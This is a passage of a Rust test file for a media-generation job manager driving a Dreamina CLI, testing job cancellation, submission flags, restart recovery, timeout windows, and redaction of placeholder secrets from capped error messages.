    assert_eq!(generator.price_calls.load(Ordering::SeqCst), 0, "start must not call pre-job price()");
    assert_eq!(jobs.list().len(), 1, "job tile is visible during upload/place/quote");
    quote_started.notified().await;
    assert_eq!(jobs.cancel(&id), json!({ "id": id, "canceled": true }), "cancel before submission must report canceled: true");
    let canceled = settle_job(&jobs, &id).await;
    assert_eq!(canceled["status"], "canceled", "{canceled}");
    assert!(!inner.steps().contains(&"node confirm".to_owned()) && !inner.steps().contains(&"node run".to_owned()));

    // Normal run places and quotes ONCE (not twice).
    cli.pause_quote.store(false, Ordering::SeqCst);
    let calls_before = inner.calls().len();
    let started2 = jobs
        .start(&json!({
            "lane": DREAMINA_LANE,
            "kind": "image",
            "model": "seedream_4.5",
            "prompt": "single pass",
            "options": { "aspectRatio": "1:1", "resolution": "2K" }
        }))
        .await
        .unwrap();
    let done = settle_job(&jobs, started2["id"].as_str().unwrap()).await;
    assert_eq!(done["status"], "done", "{done}");
    let steps_after: Vec<String> = inner.calls()[calls_before..].iter().map(|c| c.iter().take(2).cloned().collect::<Vec<_>>().join(" ")).collect();
    assert_eq!(steps_after.iter().filter(|s| *s == "node create").count(), 1, "node create runs once: {steps_after:?}");
    assert_eq!(steps_after.iter().filter(|s| *s == "node quote").count(), 1, "node quote runs once: {steps_after:?}");
    assert_eq!(generator.price_calls.load(Ordering::SeqCst), 0, "pre-job price() is never called on start");
}

/// Coordinated cancel contract: `submitted: true` is set on the job snapshot when Dreamina submits
/// a generate, rework, or promotion run, so `MediaJobs::cancel` answers `{ canceled: false, alreadySubmitted: true }`.
#[tokio::test]
async fn submitted_flag_and_cancel_already_submitted_apply_to_generate_rework_and_promotion() {
    struct HoldWait {
        inner: Arc<FakeCli>,
        wait_entered: Arc<tokio::sync::Notify>,
    }
    #[async_trait]
    impl DreaminaCli for HoldWait {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["operation".to_owned(), "wait".to_owned()]) {
                self.inner.calls.lock().unwrap().push(args);
                self.wait_entered.notify_one();
                if let Some(token) = cancel {
                    token.cancelled().await;
                }
                return CliReply { exit: 20, timed_out: false, body: Value::Null, output: String::new() };
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let wait_entered = Arc::new(tokio::sync::Notify::new());
    let cli = Arc::new(HoldWait { inner: FakeCli::new(6), wait_entered: wait_entered.clone() });
    let dreamina = Dreamina::new(cli, dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let store = Arc::new(MediaStore::new(dir.path(), io));
    let jobs = MediaJobs::new(store.clone(), DreaminaTestGenerator::new(dreamina.clone()), Some(4));

    // Seed a video draft asset so both video rework and promotion can run through MediaJobs.
    let mut draft_meta = serde_json::Map::new();
    draft_meta.insert("dreaminaDraft".into(), json!({ "projectId": "project-1", "nodeId": "node_draft", "resolutions": ["1080p"] }));
    draft_meta.insert("durationSeconds".into(), json!(5));
    let draft_asset = store.save_asset("video", DREAMINA_LANE, "seedance_2.5_draft", "draft", json!({}), "video/mp4", b"video-bytes", draft_meta).unwrap();
    let draft_id = draft_asset["id"].as_str().unwrap().to_owned();

    let cases = [
        json!({
            "lane": DREAMINA_LANE, "kind": "image", "model": "seedream_4.5",
            "prompt": "gen", "options": { "aspectRatio": "1:1", "resolution": "2K" }
        }),
        json!({
            "lane": DREAMINA_LANE, "kind": "video", "model": EDIT_UPSCALE,
            "prompt": "rework", "options": { "resolution": "4K" },
            "mediaReferences": [{ "assetId": draft_id, "kind": "video" }]
        }),
        json!({
            "lane": DREAMINA_LANE, "kind": "video", "model": EDIT_PROMOTE,
            "prompt": "promote", "options": { "resolution": "1080p" },
            "mediaReferences": [{ "assetId": draft_id, "kind": "video" }]
        }),
    ];

    for input in cases {
        let started = jobs.start(&input).await.unwrap();
        let id = started["id"].as_str().unwrap().to_owned();
        wait_entered.notified().await;
        let snap = jobs.get(&id).unwrap();
        assert_eq!(snap["submitted"], json!(true), "submitted flag must be set for {input}: {snap}");
        let reply = jobs.cancel(&id);
        assert_eq!(reply, json!({ "id": id, "canceled": false, "alreadySubmitted": true }), "cancel after submit for {input}");
        let settled = settle_job(&jobs, &id).await;
        assert_eq!(settled["status"], "failed", "{settled}");
        assert_eq!(settled["errorCode"], MEDIA_ALREADY_SUBMITTED, "{settled}");
        assert!(settled.get(JOB_ID_OPTION).is_none());
    }
}

/// Fix 6: Pre-job CLI errors (`CliReply::error_text` and wrappers like `create_canvas` / `accountError`)
/// are redacted before being capped to 500 UTF-16 code units.
#[tokio::test]
async fn pre_job_cli_errors_are_redacted_before_capping_at_500_chars() {
    let filler = "x".repeat(480);
    let reply = CliReply {
        exit: 1,
        timed_out: false,
        body: json!({
            "ok": false,
            "error": {
                "message": format!("{filler} --credit-token=tok_near_cap_999"),
                "diagnostics": [
                    { "detail": format!("{} Cookie: sid=secret_after_cap", "y".repeat(300)) }
                ]
            }
        }),
        output: String::new(),
    };
    let text = reply.error_text();
    assert!(
        text.encode_utf16().count() <= MAX_ERROR_CHARS,
        "error_text must be bounded to {MAX_ERROR_CHARS} UTF-16 chars, got {}",
        text.encode_utf16().count()
    );
    assert!(!text.contains("tok_near_cap_999"), "secret straddling the cap must be redacted before slicing: {text}");
    assert!(!text.contains("secret_after_cap"), "{text}");

    let raw_reply = CliReply { exit: 1, timed_out: false, body: Value::Null, output: format!("{} Authorization: Bearer secret_raw_jwt", "z".repeat(470)) };
    let raw_text = raw_reply.error_text();
    assert!(raw_text.encode_utf16().count() <= MAX_ERROR_CHARS);
    assert!(!raw_text.contains("secret_raw_jwt"), "raw output must be redacted before slicing: {raw_text}");

    // Wrapper errors (e.g. accountError in status()) stay bounded to 500 chars too.
    struct VerboseErrorCli(Arc<FakeCli>);
    #[async_trait]
    impl DreaminaCli for VerboseErrorCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.0.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["auth".to_owned(), "account".to_owned()]) {
                return CliReply { exit: 1, timed_out: false, body: json!({ "ok": false, "error": { "message": "e".repeat(900) } }), output: String::new() };
            }
            self.0.run(args, timeout, cancel).await
        }
    }
    let dir = tempfile::tempdir().unwrap();
    let dreamina = Dreamina::new(Arc::new(VerboseErrorCli(FakeCli::new(6))), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let status = dreamina.status().await;
    let account_err = status["accountError"].as_str().unwrap();
    assert!(
        account_err.encode_utf16().count() <= MAX_ERROR_CHARS,
        "accountError must stay bounded to {MAX_ERROR_CHARS}, got {}",
        account_err.encode_utf16().count()
    );

    // ProcessCli::install error formatting bounds the entire message including its prefix and redacts secrets.
    let install_err = format_install_error(1, "", &format!("{} --credit-token=tok_inst_999", "e".repeat(600)), "");
    assert!(install_err.starts_with("The Dreamina update did not finish (exit 1): "), "{install_err}");
    assert!(
        install_err.encode_utf16().count() <= MAX_ERROR_CHARS,
        "install error must stay bounded to {MAX_ERROR_CHARS}, got {}",
        install_err.encode_utf16().count()
    );
    assert!(!install_err.contains("tok_inst_999"), "{install_err}");
}

/// Review fix 1: Device sign-in keeps the 10-minute `--timeout=10m` / 11-minute process budget while
/// `operation wait` uses the short 15s / 90s polling window.
#[tokio::test]
async fn sign_in_wait_uses_ten_minute_timeout_while_operation_wait_uses_short_window() {
    struct RecordTimeoutsCli {
        inner: Arc<FakeCli>,
        recorded: Mutex<Vec<(String, Vec<String>, Duration)>>,
        auth_wait_seen: Arc<tokio::sync::Notify>,
    }
    #[async_trait]
    impl DreaminaCli for RecordTimeoutsCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            let step = args.iter().take(2).cloned().collect::<Vec<_>>().join(" ");
            self.recorded.lock().unwrap().push((step.clone(), args.clone(), timeout));
            if step == "auth wait" {
                self.auth_wait_seen.notify_one();
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    inner.signed_in.store(false, Ordering::SeqCst);
    let auth_wait_seen = Arc::new(tokio::sync::Notify::new());
    let cli = Arc::new(RecordTimeoutsCli { inner, recorded: Mutex::default(), auth_wait_seen: auth_wait_seen.clone() });
    let dreamina = Dreamina::new(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);

    dreamina.set(&json!({ "connected": true })).await.unwrap();
    tokio::time::timeout(Duration::from_secs(5), auth_wait_seen.notified()).await.expect("auth wait called");
    // Wait briefly until `mark_connected` finishes so we can run a generation on the same connector.
    tokio::time::timeout(Duration::from_secs(5), async {
        while !dreamina.connected().await {
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    })
    .await
    .expect("sign-in completed");

    generate_image(&dreamina, json!({ "aspectRatio": "1:1", "resolution": "2K" })).await.unwrap();
    let recorded = cli.recorded.lock().unwrap().clone();
    let (_, auth_args, auth_timeout) = recorded.iter().find(|(step, _, _)| step == "auth wait").expect("auth wait recorded");
    assert_eq!(value_of(auth_args, "--timeout"), "10m", "auth wait must keep 10m window: {auth_args:?}");
    assert_eq!(*auth_timeout, Duration::from_secs(11 * 60), "auth wait process budget must be 11m");
    let (_, op_args, op_timeout) = recorded.iter().find(|(step, _, _)| step == "operation wait").expect("operation wait recorded");
    assert_eq!(value_of(op_args, "--timeout"), "15s", "operation wait must use 15s window: {op_args:?}");
    assert_eq!(*op_timeout, Duration::from_secs(90), "operation wait process budget must be 90s");
}

/// Review fix 3: Cancelling during pre-submit persistence (right after `notify_submitted(true)` and before `cli.run`)
/// rolls back submission tracking and never invokes `node run`, `node upscale`, or `node promote`.
#[tokio::test]
async fn cancel_during_submission_persist_rolls_back_before_cli_run_for_all_paths() {
    let (_dir, cli, dreamina) = connected(6).await;
    let draft = json!({ "projectId": "project-1", "nodeId": "node_draft", "resolutions": ["1080p"] });
    let picture = finished_image().await;
    let video_draft = [clip("video", "video/mp4", Some(json!({ "dreaminaDraft": draft, "durationSeconds": 5 })))];

    for (case_name, kind, model, mut options, refs, clips, expect_delete) in [
        ("node", "image", "seedream_4.5", json!({ "aspectRatio": "1:1", "resolution": "2K" }), Vec::new(), &[][..], true),
        ("rework", "image", EDIT_UPSCALE, json!({ "resolution": "4K" }), vec![picture], &[][..], true),
        ("promotion", "video", EDIT_PROMOTE, json!({ "resolution": "1080p" }), Vec::new(), &video_draft[..], false),
    ] {
        let job_id = format!("race-job-{case_name}");
        options[JOB_ID_OPTION] = json!(job_id);
        let cancel = CancellationToken::new();
        let seen_flags = Arc::new(Mutex::new(Vec::<bool>::new()));
        let _guard = register_submitted_hook(&job_id, {
            let cancel = cancel.clone();
            let seen_flags = seen_flags.clone();
            Arc::new(move |submitted| {
                seen_flags.lock().unwrap().push(submitted);
                if submitted {
                    cancel.cancel();
                }
            })
        });
        let calls_before = cli.calls().len();
        let deleted_before = deleted_nodes(&cli).len();
        let err = dreamina
            .generate(DreaminaRequest { kind, model, prompt: "race", options: &options, references: refs, clips, cancel: &cancel, progress: &|_| {} })
            .await
            .unwrap_err();
        assert_eq!(err.code.as_deref(), Some("MEDIA_CANCELED"), "{case_name}: {err:?}");
        assert_eq!(*seen_flags.lock().unwrap(), vec![true, false], "{case_name} must roll back submitted flag");
        assert!(dreamina.pending_submissions().await.is_empty(), "{case_name} must remove persisted submission");
        let new_steps: Vec<String> = cli.calls()[calls_before..].iter().map(|c| c.iter().take(2).cloned().collect::<Vec<_>>().join(" ")).collect();
        assert!(
            !new_steps.iter().any(|step| matches!(step.as_str(), "node run" | "node upscale" | "node promote")),
            "{case_name} must not submit to CLI after cancel: {new_steps:?}"
        );
        if expect_delete {
            assert_eq!(deleted_nodes(&cli).len(), deleted_before + 1, "{case_name} must discard its unrun node");
        } else {
            assert_eq!(deleted_nodes(&cli).len(), deleted_before, "promotion must keep the user's draft node");
        }
    }
}

/// Review fix 4 & 5: Cancelling a restart-recovered job before `resume` starts settles as `failed`
/// (`MEDIA_ALREADY_SUBMITTED`) with the canvas location (never `canceled`), and transparent cutout failure
/// in `run_node` names the canvas location.
#[tokio::test]
async fn cancelling_recovered_job_before_resume_and_cutout_failure_report_canvas_location() {
    struct HoldWait {
        inner: Arc<FakeCli>,
        wait_started: Arc<tokio::sync::Notify>,
    }
    #[async_trait]
    impl DreaminaCli for HoldWait {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["operation".to_owned(), "wait".to_owned()]) {
                self.wait_started.notify_one();
                std::future::pending::<()>().await;
            }
            self.inner.run(args, timeout, cancel).await
        }
    }

    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let wait_started = Arc::new(tokio::sync::Notify::new());
    let dreamina = Dreamina::new(Arc::new(HoldWait { inner: FakeCli::new(6), wait_started: wait_started.clone() }), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let store = Arc::new(MediaStore::new(dir.path(), io));
    let jobs = MediaJobs::new(store, DreaminaTestGenerator::new(dreamina), Some(4));
    let started = jobs
        .start(&json!({
            "lane": DREAMINA_LANE,
            "kind": "image",
            "model": "seedream_4.5",
            "prompt": "cancel before resume",
            "options": { "aspectRatio": "1:1", "resolution": "2K" }
        }))
        .await
        .unwrap();
    let job_id = started["id"].as_str().unwrap().to_owned();
    wait_started.notified().await;
    let sub = read_submissions(&dir.path().join("media")).get(&job_id).cloned().unwrap();

    // Restart and cancel immediately before the spawned `resume` task executes `run_inner`.
    let restarted_cli = FakeCli::new(6);
    let restarted_dreamina = Dreamina::new(restarted_cli.clone(), dir.path(), io);
    let restarted_store = Arc::new(MediaStore::new(dir.path(), io));
    let restarted_jobs = MediaJobs::new(restarted_store, DreaminaTestGenerator::new(restarted_dreamina), Some(4));
    assert_eq!(restarted_jobs.cancel(&job_id), json!({ "id": job_id, "canceled": false, "alreadySubmitted": true }));
    let settled = settle_job(&restarted_jobs, &job_id).await;
    assert_eq!(settled["status"], "failed", "recovered job cancelled before resume must stay failed: {settled}");
    assert_eq!(settled["errorCode"], MEDIA_ALREADY_SUBMITTED, "{settled}");
    let err_msg = settled["error"].as_str().unwrap();
    assert!(err_msg.contains("https://dreamina.example/canvas") && err_msg.contains(&sub.project_id) && err_msg.contains(&sub.node_id), "{err_msg}");
    assert!(!restarted_cli.steps().contains(&"operation wait".to_owned()), "cancelled resume should not spawn operation wait");

    // Review fix 5: transparent cutout failure in `run_node` names the canvas URL, project, and node.
    struct CancelOnCutout {
        inner: Arc<FakeCli>,
        cancel: CancellationToken,
    }
    #[async_trait]
    impl DreaminaCli for CancelOnCutout {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["node".to_owned(), "cutout".to_owned()]) {
                self.cancel.cancel();
            }
            self.inner.run(args, timeout, cancel).await
        }
    }
    let dir2 = tempfile::tempdir().unwrap();
    let cancel = CancellationToken::new();
    let inner2 = FakeCli::new(6);
    let dreamina2 = Dreamina::new(Arc::new(CancelOnCutout { inner: inner2.clone(), cancel: cancel.clone() }), dir2.path(), io);
    dreamina2.set(&json!({ "connected": true })).await.unwrap();
    let failure = dreamina2
        .generate(DreaminaRequest {
            kind: "image",
            model: "seedream_4.5",
            prompt: "transparent cutout",
            options: &json!({ "aspectRatio": "1:1", "resolution": "2K", "background": "transparent" }),
            references: Vec::new(),
            clips: &[],
            cancel: &cancel,
            progress: &|_| {},
        })
        .await
        .unwrap_err();
    assert_eq!(failure.code.as_deref(), Some(MEDIA_ALREADY_SUBMITTED));
    let created_call = inner2.call_of("node create");
    let created_node = value_of(&created_call, "--node-id");
    assert!(
        failure.message.contains("https://dreamina.example/canvas") && failure.message.contains("project-1") && failure.message.contains(created_node),
        "cutout fallback must name submission location: {}",
        failure.message
    );
}
